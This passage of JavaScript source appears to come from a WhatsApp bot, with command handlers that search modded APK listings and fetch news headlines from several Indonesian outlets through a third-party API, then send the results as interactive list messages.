          const response = await axios.get(`https://api.cuki.biz.id/api/apk/an1?apikey=${cukiApiKey}&search=${encodeURIComponent(text)}`)
          if (response.data && response.data.statusCode === 200) {
            const results = response.data.results || []
            if (results.length === 0) {
              return reply(sock, jid, `> ⬣ ᴀᴘʟɪᴋᴀꜱɪ ᴛɪᴅᴀᴋ ᴅɪᴛᴇᴍᴜᴋᴀɴ ᴜɴᴛᴜᴋ ǫᴜᴇʀʏ: \`${text}\``, msg)
            }
            const topApk = results[0]
            const sections = [
              {
                title: '✦ 𝗵𝗮𝘀𝗶𝗹 𝘂𝘁𝗮𝗺𝗮',
                highlight_label: 'ᴅᴏᴡɴʟᴏᴀᴅ',
                rows: [
                  {
                    title: `📥 ${topApk.title}`,
                    id: `${config.prefix}openapk ${topApk.title}`,
                    description: `𝗱𝗲𝘃: ${topApk.developer} | ⭐ ${topApk.rating.value} (${topApk.type})`
                  }
                ]
              }
            ]
            if (results.length > 1) {
              sections.push({
                title: '✦ 𝗮𝗹𝘁𝗲𝗿𝗻𝗮𝘁𝗶𝗳 𝗹𝗮𝗶𝗻𝗻𝘆𝗮',
                highlight_label: 'ᴄᴀʀɪ',
                rows: results.slice(1, 6).map(apk => ({
                  title: `📦 ${apk.title}`,
                  id: `${config.prefix}openapk ${apk.title}`,
                  description: `𝗱𝗲𝘃: ${apk.developer} | 𝘁𝗶𝗽𝗲: ${apk.type}`
                }))
              })
            }
            let apkBodyText = `> 乂 *𝗔𝗡𝟭\n\n`
            apkBodyText += `╭─[ ✦ *ʀᴇ recomendation* ]\n`
            apkBodyText += `│ ⬡ ɴᴀᴍᴀ : ${topApk.title}\n`
            apkBodyText += `│ ⬡ ᴅᴇᴠᴇʟᴏᴘᴇʀ : ${topApk.developer}\n`
            apkBodyText += `│ ⬡ ʀᴀᴛɪɴɢ : \`${topApk.rating.value}\` (${topApk.rating.percentage}%)\n`
            apkBodyText += `│ ⬡ ᴛɪᴘᴇ : \`${topApk.type}\`\n`
            apkBodyText += `╰─⬣\n\n`
            apkBodyText += `ᴋʟɪᴋ ᴛᴏᴍʙᴏʟ ᴅɪ ʙᴀᴡᴀʜ ᴜɴᴛᴜᴋ ᴍᴇʟɪʜᴀᴛ ᴅᴀꜰᴛᴀʀ ᴀᴘᴋ ᴀᴛᴀᴜ ʟᴀɴɢꜱᴜɴɢ ᴅᴏᴡɴʟᴏᴀᴅ!`
            let dynamicHeader = null
            try {
              const mediaObj = await prepareWAMessageMedia(
                { image: { url: topApk.image } },
                { upload: sock.waUploadToServer }
              )
              if (mediaObj && mediaObj.imageMessage) {
                dynamicHeader = {
                  title: '',
                  subtitle: '',
                  hasMediaAttachment: true,
                  imageMessage: mediaObj.imageMessage
                }
              }
            } catch (e) {}
            const interactiveApk = {
              body: { text: apkBodyText.trim() },
              footer: { text: `✦ ᴀɴ1 ᴀᴘᴋ ᴍᴏᴅ sʏsᴛᴇᴍ` },
              ...(dynamicHeader ? { header: dynamicHeader } : {}),
              nativeFlowMessage: {
                messageParamsJson: JSON.stringify({
                  bottom_sheet: {
                    in_thread_buttons_limit: 2,
                    divider_indices: [],
                    list_title: '乂 𝗗𝗔𝗙𝗧𝗔𝗥 𝗔𝗣𝗞 𝗠𝗢𝗗',
                    button_title: '📥 𝗟𝗜𝗛𝗔𝗧 𝗔𝗣𝗞'
                  }
                }),
                buttons: [
                  {
                    name: 'single_select',
                    buttonParamsJson: JSON.stringify({
                      title: '📥 𝗣𝗜𝗟𝗜𝗛 𝗔𝗣𝗞',
                      sections
                    })
                  },
                  {
                    name: 'cta_url',
                    buttonParamsJson: JSON.stringify({
                      display_text: `🌐 ʟɪɴᴋ ᴜᴛᴀᴍᴀ`,
                      url: topApk.link,
                      merchant_url: topApk.link
                    })
                  }
                ]
              }
            }
            const msgApk = generateWAMessageFromContent(jid, {
              viewOnceMessage: {
                message: {
                  messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
                  interactiveMessage: interactiveApk
                }
              }
            }, { quoted: fakeEventCombo, userJid: sock.user.jid })
            await sock.relayMessage(jid, msgApk.message, { messageId: msgApk.key.id })
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

            //---------------------[ BERITA / ANTARA ] -----------------------\\

            case 'berita':
      case 'antara': {
        try {
          const response = await axios.get(`https://api.cuki.biz.id/api/berita/antara?apikey=${cukiApiKey}`)
          if (response.data && response.data.statusCode === 200 && response.data.success) {
            const results = response.data.data || []
            if (results.length === 0) {
              return reply(sock, jid, '> ⬣ ᴛɪᴅᴀᴋ ᴀᴅᴀ ʙᴇʀɪᴛᴀ ᴛᴇʀʙᴀʀᴜ ꜱᴀᴀᴛ ɪɴɪ.', msg)
            }

            const topNews = results[0]
            const sections = [
              {
                title: '✦ 𝗱𝗮𝗳𝘁𝗮𝗿 𝗯𝗲𝗿𝗶𝘁𝗮 𝘁𝗲𝗿𝗯𝗮𝗿𝘂',
                highlight_label: 'ʙᴀᴄᴀ',
                rows: results.slice(0, 10).map((news, idx) => ({
                  title: `📰 ${news.category}`,
                  id: `${config.prefix}bacaberita ${news.link}`,
                  description: news.title.slice(0, 60) + '...'
                }))
              }
            ]

            let beritaText = `> 乂 *𝗔𝗡𝗧𝗔𝗥𝗔\n\n`
            beritaText += `╭─[ ✦ *ʜᴇᴀᴅʟɪɴᴇ ɴᴇᴡꜱ* ]\n`
            results.slice(0, 5).forEach((news, idx) => {
              beritaText += `│ ⬡ [${idx + 1}] *[${news.category}]* ${news.title}\n`
            })
            beritaText += `╰─⬣\n\n`
            beritaText += `ᴘɪʟɪʜ ʙᴇʀɪᴛᴀ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪʙᴀᴄᴀ ᴍᴇʟᴀʟᴜɪ ᴛᴏᴍʙᴏʟ ᴅɪ ʙᴀᴡᴀʜ ɪɴɪ, ʙᴏᴛ ᴀᴋᴀɴ ᴍᴇɴɢᴀᴍʙɪʟ ᴅᴀɴ ᴍᴇʀᴇᴋᴀᴘ ɪꜱɪ ʙᴇʀɪᴛᴀɴʏᴀ ʟᴀɴɢꜱᴜɴɢ ᴋᴇ ꜱɪɴɪ.`

            let dynamicHeader = null
            try {
              const mediaObj = await prepareWAMessageMedia(
                { image: { url: topNews.image } },
                { upload: sock.waUploadToServer }
              )
              if (mediaObj && mediaObj.imageMessage) {
                dynamicHeader = {
                  title: '',
                  subtitle: '',
                  hasMediaAttachment: true,
                  imageMessage: mediaObj.imageMessage
                }
              }
            } catch (e) {}

            const interactiveBerita = {
              body: { text: beritaText.trim() },
              footer: { text: `✦ ᴀɴᴛᴀʀᴀ ɴᴇᴡs ʀᴇᴀᴅᴇʀ sʏsᴛᴇᴍ` },
              ...(dynamicHeader ? { header: dynamicHeader } : {}),
              nativeFlowMessage: {
                messageParamsJson: JSON.stringify({
                  bottom_sheet: {
                    in_thread_buttons_limit: 2,
                    divider_indices: [],
                    list_title: '乂 𝗣𝗜𝗟𝗜𝗛 𝗕𝗘𝗥𝗜𝗧𝗔',
                    button_title: '📰 𝗕𝗔𝗖𝗔 𝗕𝗘𝗥𝗜𝗧𝗔'
                  }
                }),
                buttons: [
                  {
                    name: 'single_select',
                    buttonParamsJson: JSON.stringify({
                      title: '📰 𝗣𝗜𝗟𝗜𝗛 𝗕𝗘𝗥𝗜𝗧𝗔',
                      sections
                    })
                  }
                ]
              }
            }

            const msgBerita = generateWAMessageFromContent(jid, {
              viewOnceMessage: {
                message: {
                  messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
                  interactiveMessage: interactiveBerita
                }
              }
            }, { quoted: fakeEventCombo, userJid: sock.user.jid })

            await sock.relayMessage(jid, msgBerita.message, { messageId: msgBerita.key.id })
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

            //---------------------[ CNBC ] -----------------------\\

            case 'cnbc': {
        try {
          const response = await axios.get(`https://api.cuki.biz.id/api/berita/CNBC?apikey=${cukiApiKey}`)
          if (response.data && response.data.statusCode === 200 && response.data.success) {
            const results = response.data.data || []
            if (results.length === 0) {
              return reply(sock, jid, '> ⬣ ᴛɪᴅᴀᴋ ᴀᴅᴀ ʙᴇʀɪᴛᴀ ᴛᴇʀʙᴀʀᴜ ꜱᴀᴀᴛ ɪɴɪ.', msg)
            }

            const topNews = results[0]
            const sections = [
              {
                title: '✦ 𝗱𝗮𝗳𝘁𝗮𝗿 𝗯𝗲𝗿𝗶𝘁𝗮 𝘁𝗲𝗿𝗯𝗮𝗿𝘂',
                highlight_label: 'ʙᴀᴄᴀ',
                rows: results.slice(0, 10).map((news) => ({
                  title: `📰 𝗰𝗻𝗯𝗰 𝗻𝗲𝘄𝘀`,
                  id: `${config.prefix}bacaberita ${news.link}`,
                  description: news.title.slice(0, 60) + '...'
                }))
              }
            ]

            let beritaText = `> 乂 *𝗖𝗡𝗕𝗖\n\n`
            beritaText += `╭─[ ✦ *ʜᴇᴀᴅʟɪɴᴇ ɴᴇᴡꜱ* ]\n`
            results.slice(0, 5).forEach((news, idx) => {
              beritaText += `│ ⬡ [${idx + 1}] ${news.title}\n`
            })
            beritaText += `╰─⬣\n\n`
            beritaText += `ᴘɪʟɪʜ ʙᴇʀɪᴛᴀ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪʙᴀᴄᴀ ᴍᴇʟᴀʟᴜɪ ᴛᴏᴍʙᴏʟ ᴅɪ ʙᴀᴡᴀʜ ɪɴɪ, ʙᴏᴛ ᴀᴋᴀɴ ᴍᴇɴɢᴀᴍʙɪʟ ᴅᴀɴ ᴍᴇʀᴇᴋᴀᴘ ɪꜱɪ ʙᴇʀɪᴛᴀɴʏᴀ ʟᴀɴɢꜱᴜɴɢ ᴋᴇ ꜱɪɴɪ.`

            let dynamicHeader = null
            try {
              const mediaObj = await prepareWAMessageMedia(
                { image: { url: topNews.image } },
                { upload: sock.waUploadToServer }
              )
              if (mediaObj && mediaObj.imageMessage) {
                dynamicHeader = {
                  title: '',
                  subtitle: '',
                  hasMediaAttachment: true,
                  imageMessage: mediaObj.imageMessage
                }
              }
            } catch (e) {}

            const interactiveBerita = {
              body: { text: beritaText.trim() },
              footer: { text: `✦ ᴄɴʙᴄ ɴᴇᴡs ʀᴇᴀᴅᴇʀ sʏsᴛᴇᴍ` },
              ...(dynamicHeader ? { header: dynamicHeader } : {}),
              nativeFlowMessage: {
                messageParamsJson: JSON.stringify({
                  bottom_sheet: {
                    in_thread_buttons_limit: 2,
                    divider_indices: [],
                    list_title: '乂 𝗣𝗜𝗟𝗜𝗛 𝗕𝗘𝗥𝗜𝗧𝗔',
                    button_title: '📰 𝗕𝗔𝗖𝗔 𝗕𝗘𝗥𝗜𝗧𝗔'
                  }
                }),
                buttons: [
                  {
                    name: 'single_select',
                    buttonParamsJson: JSON.stringify({
                      title: '📰 𝗣𝗜𝗟𝗜𝗛 𝗕𝗘𝗥𝗜𝗧𝗔',
                      sections
                    })
                  }
                ]
              }
            }

            const msgBerita = generateWAMessageFromContent(jid, {
              viewOnceMessage: {
                message: {
                  messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
                  interactiveMessage: interactiveBerita
                }
              }
            }, { quoted: fakeEventCombo, userJid: sock.user.jid })

            await sock.relayMessage(jid, msgBerita.message, { messageId: msgBerita.key.id })
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ CNN ] -----------------------\\

      case 'cnn': {
        try {
          const response = await axios.get(`https://api.cuki.biz.id/api/berita/cnn?apikey=${cukiApiKey}`)
          if (response.data && response.data.statusCode === 200 && response.data.success) {
            const results = response.data.results.news || []
            if (results.length === 0) {
              return reply(sock, jid, '> ⬣ ᴛɪᴅᴀᴋ ᴀᴅᴀ ʙᴇʀɪᴛᴀ ᴛᴇʀʙᴀʀᴜ ꜱᴀᴀᴛ ɪɴɪ.', msg)
            }

            const topNews = results[0].news
            const sections = [
              {
                title: '✦ 𝗱𝗮𝗳𝘁𝗮𝗿 𝗯𝗲𝗿𝗶𝘁𝗮 𝘁𝗲𝗿𝗯𝗮𝗿𝘂',
                highlight_label: 'ʙᴀᴄᴀ',
                rows: results.slice(0, 10).map((item) => ({
                  title: `📰 ${item.news.category || '𝗖𝗡𝗡'}`,
                  id: `${config.prefix}bacaberita ${item.news.url}`,
                  description: item.news.title.slice(0, 60) + '...'
                }))
              }
            ]

            let beritaText = `> 乂 *𝗖𝗡𝗡\n\n`
            beritaText += `╭─[ ✦ *ʜᴇᴀᴅʟɪɴᴇ ɴᴇᴡꜱ* ]\n`
            results.slice(0, 5).forEach((item, idx) => {
              beritaText += `│ ⬡ [${idx + 1}] *[${item.news.category}]* ${item.news.title}\n`
            })
            beritaText += `╰─⬣\n\n`
            beritaText += `ᴘɪʟɪʜ ʙᴇʀɪᴛᴀ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪʙᴀᴄᴀ ᴍᴇʟᴀʟᴜɪ ᴛᴏᴍʙᴏʟ ᴅɪ ʙᴀᴡᴀʜ ɪɴɪ, ʙᴏᴛ ᴀᴋᴀɴ ᴍᴇɴɢᴀᴍʙɪʟ ᴅᴀɴ ᴍᴇʀᴇᴋᴀᴘ ɪꜱɪ ʙᴇʀɪᴛᴀɴʏᴀ ʟᴀɴɢꜱᴜɴɢ ᴋᴇ ꜱɪɴɪ.`

            let dynamicHeader = null
            try {
              const mediaObj = await prepareWAMessageMedia(
                { image: { url: topNews.image } },
                { upload: sock.waUploadToServer }
              )
              if (mediaObj && mediaObj.imageMessage) {
                dynamicHeader = {
                  title: '',
                  subtitle: '',
                  hasMediaAttachment: true,
                  imageMessage: mediaObj.imageMessage
                }
              }
            } catch (e) {}

            const interactiveBerita = {
              body: { text: beritaText.trim() },
              footer: { text: `✦ ᴄɴɴ ɴᴇᴡs ʀᴇᴀᴅᴇʀ sʏsᴛᴇᴍ` },
              ...(dynamicHeader ? { header: dynamicHeader } : {}),
              nativeFlowMessage: {
                messageParamsJson: JSON.stringify({
                  bottom_sheet: {
                    in_thread_buttons_limit: 2,
                    divider_indices: [],
                    list_title: '乂 𝗣𝗜𝗟𝗜𝗛 𝗕𝗘𝗥𝗜𝗧𝗔',
                    button_title: '📰 𝗕𝗔𝗖𝗔 𝗕𝗘𝗥𝗜𝗧𝗔'
                  }
                }),
                buttons: [
                  {
                    name: 'single_select',
                    buttonParamsJson: JSON.stringify({
                      title: '📰 𝗣𝗜𝗟𝗜𝗛 𝗕𝗘𝗥𝗜𝗧𝗔',
                      sections
                    })
                  }
                ]
              }
            }

            const msgBerita = generateWAMessageFromContent(jid, {
              viewOnceMessage: {
                message: {
                  messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
                  interactiveMessage: interactiveBerita
                }
              }
            }, { quoted: fakeEventCombo, userJid: sock.user.jid })

            await sock.relayMessage(jid, msgBerita.message, { messageId: msgBerita.key.id })
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ KOMPAS ] -----------------------\\

      case 'kompas': {
        try {
          const response = await axios.get(`https://api.cuki.biz.id/api/berita/kompas?apikey=${cukiApiKey}`)
          if (response.data && response.data.statusCode === 200 && response.data.success) {
            const results = response.data.data || []
            if (results.length === 0) {
              return reply(sock, jid, '> ⬣ ᴛɪᴅᴀᴋ ᴀᴅᴀ ʙᴇʀɪᴛᴀ ᴛᴇʀʙᴀʀᴜ ꜱᴀᴀᴛ ɪɴɪ.', msg)
            }

            const topNews = results[0]
            const sections = [
              {
                title: '✦ 𝗱𝗮𝗳𝘁𝗮𝗿 𝗯𝗲𝗿𝗶𝘁𝗮 𝘁𝗲𝗿𝗯𝗮𝗿𝘂',
                highlight_label: 'ʙᴀᴄᴀ',
                rows: results.slice(0, 10).map((news) => ({
                  title: `📰 ${news.category || '𝗞𝗼𝗺𝗽𝗮𝘀'}`,
                  id: `${config.prefix}bacaberita ${news.link}`,
                  description: news.title.slice(0, 60) + '...'
                }))
              }
            ]

            let beritaText = `> 乂 *𝗞𝗢𝗠𝗣𝗔𝗦\n\n`
            beritaText += `╭─[ ✦ *ʜᴇᴀᴅʟɪɴᴇ ɴᴇᴡꜱ* ]\n`
            results.slice(0, 5).forEach((news, idx) => {
              beritaText += `│ ⬡ [${idx + 1}] *[${news.category}]* ${news.title}\n`
            })
            beritaText += `╰─⬣\n\n`
            beritaText += `ᴘɪʟɪʜ ʙᴇʀɪᴛᴀ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪʙᴀᴄᴀ ᴍᴇʟᴀʟᴜɪ ᴛᴏᴍʙᴏʟ ᴅɪ ʙᴀᴡᴀʜ ɪɴɪ, ʙᴏᴛ ᴀᴋᴀɴ ᴍᴇɴɢᴀᴍʙɪʟ ᴅᴀɴ ᴍᴇʀᴇᴋᴀᴘ ɪꜱɪ ʙᴇʀɪᴛᴀɴʏᴀ ʟᴀɴɢꜱᴜɴɢ ᴋᴇ ꜱɪɴɪ.`

            let dynamicHeader = null
            try {
              const mediaObj = await prepareWAMessageMedia(
                { image: { url: topNews.image } },
                { upload: sock.waUploadToServer }
              )
              if (mediaObj && mediaObj.imageMessage) {
                dynamicHeader = {
                  title: '',
                  subtitle: '',
                  hasMediaAttachment: true,
                  imageMessage: mediaObj.imageMessage
                }
              }
            } catch (e) {}

            const interactiveBerita = {
              body: { text: beritaText.trim() },
              footer: { text: `✦ ᴋᴏᴍᴘᴀs ɴᴇᴡs ʀᴇᴀᴅᴇʀ sʏsᴛᴇᴍ` },
              ...(dynamicHeader ? { header: dynamicHeader } : {}),
              nativeFlowMessage: {
                messageParamsJson: JSON.stringify({
                  bottom_sheet: {
                    in_thread_buttons_limit: 2,
                    divider_indices: [],
                    list_title: '乂 𝗣𝗜𝗟𝗜𝗛 𝗕𝗘𝗥𝗜𝗧𝗔',
                    button_title: '📰 𝗕𝗔𝗖𝗔 𝗕𝗘𝗥𝗜𝗧𝗔'
                  }
                }),
                buttons: [
                  {
                    name: 'single_select',
                    buttonParamsJson: JSON.stringify({
                      title: '📰 𝗣𝗜𝗟𝗜𝗛 𝗕𝗘𝗥𝗜𝗧𝗔',
                      sections
                    })
                  }
                ]
              }
            }

            const msgBerita = generateWAMessageFromContent(jid, {
              viewOnceMessage: {
                message: {
                  messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
                  interactiveMessage: interactiveBerita
                }
              }
            }, { quoted: fakeEventCombo, userJid: sock.user.jid })

            await sock.relayMessage(jid, msgBerita.message, { messageId: msgBerita.key.id })
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

            //---------------------[ MERDEKA ] -----------------------\\

            case 'merdeka': {
        try {
          const response = await axios.get(`https://api.cuki.biz.id/api/berita/merdeka?apikey=${cukiApiKey}`)
          if (response.data && response.data.statusCode === 200 && response.data.success) {
            const results = response.data.data || []
            if (results.length === 0) {
              return reply(sock, jid, '> ⬣ ᴛɪᴅᴀᴋ ᴀᴅᴀ ʙᴇʀɪᴛᴀ ᴛᴇʀʙᴀʀᴜ ꜱᴀᴀᴛ ɪɴɪ.', msg)
            }

            const topNews = results[0]
            const sections = [
              {
                title: '✦ 𝗱𝗮𝗳𝘁𝗮𝗿 𝗯𝗲𝗿𝗶𝘁𝗮 𝘁𝗲𝗿𝗯𝗮𝗿𝘂',
                highlight_label: 'ʙᴀᴄᴀ',
                rows: results.slice(0, 10).map((news) => ({
                  title: `📰 ${news.category || '𝗠𝗲𝗿𝗱𝗲𝗸𝗮'}`,
                  id: `${config.prefix}bacaberita ${news.link}`,
                  description: news.title.slice(0, 60) + '...'
                }))
              }
            ]

            let beritaText = `> 乂 *𝗠𝗘𝗥𝗗𝗘𝗞𝗔\n\n`
            beritaText += `╭─[ ✦ *ʜᴇᴀᴅʟɪɴᴇ ɴᴇᴡꜱ* ]\n`
            results.slice(0, 5).forEach((news, idx) => {
              beritaText += `│ ⬡ [${idx + 1}] *[${news.category}]* ${news.title}\n`
            })
            beritaText += `╰─⬣\n\n`
            beritaText += `ᴘɪʟɪʜ ʙᴇʀɪᴛᴀ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪʙᴀᴄᴀ ᴍᴇʟᴀʟᴜɪ ᴛᴏᴍʙᴏʟ ᴅɪ ʙᴀᴡᴀʜ ɪɴɪ, ʙᴏᴛ ᴀᴋᴀɴ ᴍᴇɴɢᴀᴍʙɪʟ ᴅᴀɴ ᴍᴇʀᴇᴋᴀᴘ ɪꜱɪ ʙᴇʀɪᴛᴀɴʏᴀ ʟᴀɴɢꜱᴜɴɢ ᴋᴇ ꜱɪɴɪ.`

            let dynamicHeader = null
            try {
              const mediaObj = await prepareWAMessageMedia(
                { image: { url: topNews.image } },
                { upload: sock.waUploadToServer }
              )
              if (mediaObj && mediaObj.imageMessage) {
                dynamicHeader = {
                  title: '',
                  subtitle: '',
                  hasMediaAttachment: true,
                  imageMessage: mediaObj.imageMessage
                }
              }
            } catch (e) {}

            const interactiveBerita = {
              body: { text: beritaText.trim() },
              footer: { text: `✦ ᴍᴇʀᴅᴇᴋᴀ ɴᴇᴡs ʀᴇᴀᴅᴇʀ sʏsᴛᴇᴍ` },
              ...(dynamicHeader ? { header: dynamicHeader } : {}),
              nativeFlowMessage: {
                messageParamsJson: JSON.stringify({
                  bottom_sheet: {
                    in_thread_buttons_limit: 2,
                    divider_indices: [],
                    list_title: '乂 𝗣𝗜𝗟𝗜𝗛 𝗕𝗘𝗥𝗜𝗧𝗔',
                    button_title: '📰 𝗕𝗔𝗖𝗔 𝗕𝗘𝗥𝗜𝗧𝗔'
                  }
                }),
                buttons: [
                  {
                    name: 'single_select',
                    buttonParamsJson: JSON.stringify({
                      title: '📰 𝗣𝗜𝗟𝗜𝗛 𝗕𝗘𝗥𝗜𝗧𝗔',
                      sections
                    })
                  }
                ]
              }
            }

            const msgBerita = generateWAMessageFromContent(jid, {
              viewOnceMessage: {
                message: {
                  messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
                  interactiveMessage: interactiveBerita
                }
              }
            }, { quoted: fakeEventCombo, userJid: sock.user.jid })

            await sock.relayMessage(jid, msgBerita.message, { messageId: msgBerita.key.id })
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ SUARA ] -----------------------\\

      case 'suara': {
        try {
          const response = await axios.get(`https://api.cuki.biz.id/api/berita/suara?apikey=${cukiApiKey}`)
          if (response.data && response.data.statusCode === 200 && response.data.status) {
            const results = response.data.data || []
            if (results.length === 0) {
              return reply(sock, jid, '> ⬣ ᴛɪᴅᴀᴋ ᴀᴅᴀ ʙᴇʀɪᴛᴀ ᴛᴇʀʙᴀʀᴜ ꜱᴀᴀᴛ ɪɴɪ.', msg)
            }

            const topNews = results[0]
            const sections = [
              {
                title: '✦ 𝗱𝗮𝗳𝘁𝗮𝗿 𝗯𝗲𝗿𝗶𝘁𝗮 𝘁𝗲𝗿𝗯𝗮𝗿𝘂',
                highlight_label: 'ʙᴀᴄᴀ',
                rows: results.slice(0, 10).map((news) => ({
                  title: `📰 ${news.category || '𝗦𝘂𝗮𝗿𝗮'}`,
                  id: `${config.prefix}bacaberita ${news.link}`,
                  description: news.title.slice(0, 60) + '...'
                }))
              }
            ]

            let beritaText = `> 乂 *𝗦𝗨𝗔𝗥𝗔\n\n`
            beritaText += `╭─[ ✦ *ʜᴇᴀᴅʟɪɴᴇ ɴᴇᴡꜱ* ]\n`
            results.slice(0, 5).forEach((news, idx) => {
              beritaText += `│ ⬡ [${idx + 1}] *[${news.category}]* ${news.title}\n`
            })
            beritaText += `╰─⬣\n\n`
            beritaText += `ᴘɪʟɪʜ ʙᴇʀɪᴛᴀ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪʙᴀᴄᴀ ᴍᴇʟᴀʟᴜɪ ᴛᴏᴍʙᴏʟ ᴅɪ ʙᴀᴡᴀʜ ɪɴɪ, ʙᴏᴛ ᴀᴋᴀɴ ᴍᴇɴɢᴀᴍʙɪʟ ᴅᴀɴ ᴍᴇʀᴇᴋᴀᴘ ɪꜱɪ ʙᴇʀɪᴛᴀɴʏᴀ ʟᴀɴɢꜱᴜɴɢ ᴋᴇ ꜱɪɴɪ.`

            let dynamicHeader = null
            try {
              const mediaObj = await prepareWAMessageMedia(
                { image: { url: topNews.image } },
                { upload: sock.waUploadToServer }
              )
              if (mediaObj && mediaObj.imageMessage) {
                dynamicHeader = {
                  title: '',
                  subtitle: '',
                  hasMediaAttachment: true,
                  imageMessage: mediaObj.imageMessage
                }
              }
            } catch (e) {}

            const interactiveBerita = {
              body: { text: beritaText.trim() },
